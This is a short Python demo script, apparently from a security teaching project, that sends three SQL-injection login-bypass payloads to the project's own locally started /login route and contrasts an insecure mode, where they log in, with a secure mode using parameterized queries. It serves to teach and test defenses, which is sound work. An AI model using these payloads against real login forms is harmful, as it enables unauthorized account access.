# OWNER: Amina (Security + Testing layer)
# PURPOSE: SQL-injection login bypass demo (A03), against the real /login route.
# Run:  python demo/03_sqli.py
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import requests  # noqa: E402

from demo._common import banner, print_audit, start  # noqa: E402

PAYLOADS = ["admin' --", "' OR '1'='1' --", "x' OR 1=1 --"]


def run(secure: bool):
    server, base_url = start(secure)
    try:
        banner(f"SQL injection against /login  (SECURE_MODE={'1' if secure else '0'})")
        for payload in PAYLOADS:
            r = requests.post(f"{base_url}/login", json={"username": payload, "password": "wrong"})
            who = r.json().get("user", {}).get("username") if r.ok else r.json().get("error")
            print(f"  username={payload!r:24} -> HTTP {r.status_code}  {who}")
        if secure:
            print("Result: every payload is rejected; the parameterized query is not fooled, and each try is logged:")
        else:
            print("Result: the payloads log in without a valid password (and the audit log shows LOGIN_OK):")
        print_audit(["LOGIN_FAIL", "LOGIN_OK"])
    finally:
        server.shutdown()


if __name__ == "__main__":
    run(secure=False)
    run(secure=True)
